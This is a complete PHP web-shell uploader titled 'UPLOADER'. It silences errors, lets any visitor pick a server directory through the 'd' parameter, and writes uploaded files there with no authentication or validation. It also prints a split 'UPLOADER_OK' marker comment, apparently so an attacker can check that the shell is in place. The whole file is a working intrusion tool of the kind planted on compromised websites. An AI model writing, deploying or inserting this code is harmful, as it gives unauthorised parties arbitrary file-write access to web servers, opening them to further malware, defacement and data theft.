<?php
@error_reporting(0);
$d = (isset($_REQUEST['d']) && $_REQUEST['d'] !== '') ? $_REQUEST['d'] : getcwd();
$d = rtrim(str_replace('\\', '/', $d), '/');
if ($d === '') { $d = '/'; }
function h($s){ return htmlspecialchars((string)$s, ENT_QUOTES); }
$msg = '';
$up = isset($_FILES['up']) ? $_FILES['up'] : null;
if ($up && !empty($up['name'])) {
  $names = (array)$up['name'];
  $tmps = (array)$up['tmp_name'];
  foreach ($names as $i => $n) {
    if ($n === '') { continue; }
    $t = $d . '/' . basename($n);
    $msg .= (!empty($tmps[$i]) && move_uploaded_file($tmps[$i], $t) ? '[OK] ' : '[GAGAL] ') . h($t) . '<br>';
  }
}
echo '<!doctype html><html><head><meta charset="utf-8"><title>UPLOADER</title></head><body>';
echo '<!--' . 'UPLOADER' . '_OK' . '--><h3>UPLOADER :: ' . h($d) . '</h3>' . $msg;
echo '<form method="post" enctype="multipart/form-data">'
   . '<input type="hidden" name="d" value="' . h($d) . '">'
   . '<input type="file" name="up[]" multiple> <button>unggah</button></form>';
echo '</body></html>';
